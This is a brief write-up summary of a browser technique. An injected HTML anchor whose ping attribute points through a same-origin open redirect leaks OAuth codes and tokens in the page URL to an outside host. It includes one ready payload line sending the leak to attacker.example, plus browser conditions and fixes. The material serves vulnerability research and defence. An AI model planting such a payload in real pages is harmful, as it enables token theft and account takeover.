---
title: "Ping Me to Take You Over: One Click, One Redirect, Zero JavaScript"
date: 2026-12-29
source: "https://blog.voorivex.team/ping-me-to-take-you-over"
vuln: xss
tags: [ping, url-leak, fragment, open-redirect, oauth, html-injection]
---

# Ping attribute URL fragment leak via same-origin open redirect

Precondition: HTML injection on an HTTPS page whose URL holds a token/code in query or fragment, plus any same-origin 3xx open redirect (status code irrelevant).
Payload, no JavaScript:
```html
<a href="https://anything.example/" ping="https://target.example/redirect?url=https://attacker.example/">click me</a>
```
On click Chromium/WebKit send `POST` with `Content-Type: text/ping`, body `PING`, `Ping-From: <full document URL incl. #fragment>`, `Ping-To: <href>`.
The origin check runs once when the ping request is created; a same-origin ping URL passes it, so the first hop sees `Ping-From: https://target.example/?code=xyz#token=xyz`.
The 3xx redirect forwards the request to `GET https://attacker.example/` with `Ping-From` and `Ping-To` still attached (Fetch redirects strip `Authorization`/`Content-*`, not `Ping-From`).
On plain HTTP pages the origin check is skipped entirely; Firefox drops the ping headers on redirects; CSP `connect-src` checks the redirect hop and can block the leak.
Fix: eliminate same-origin open redirects, set restrictive `connect-src`, avoid secrets in URL query/fragment.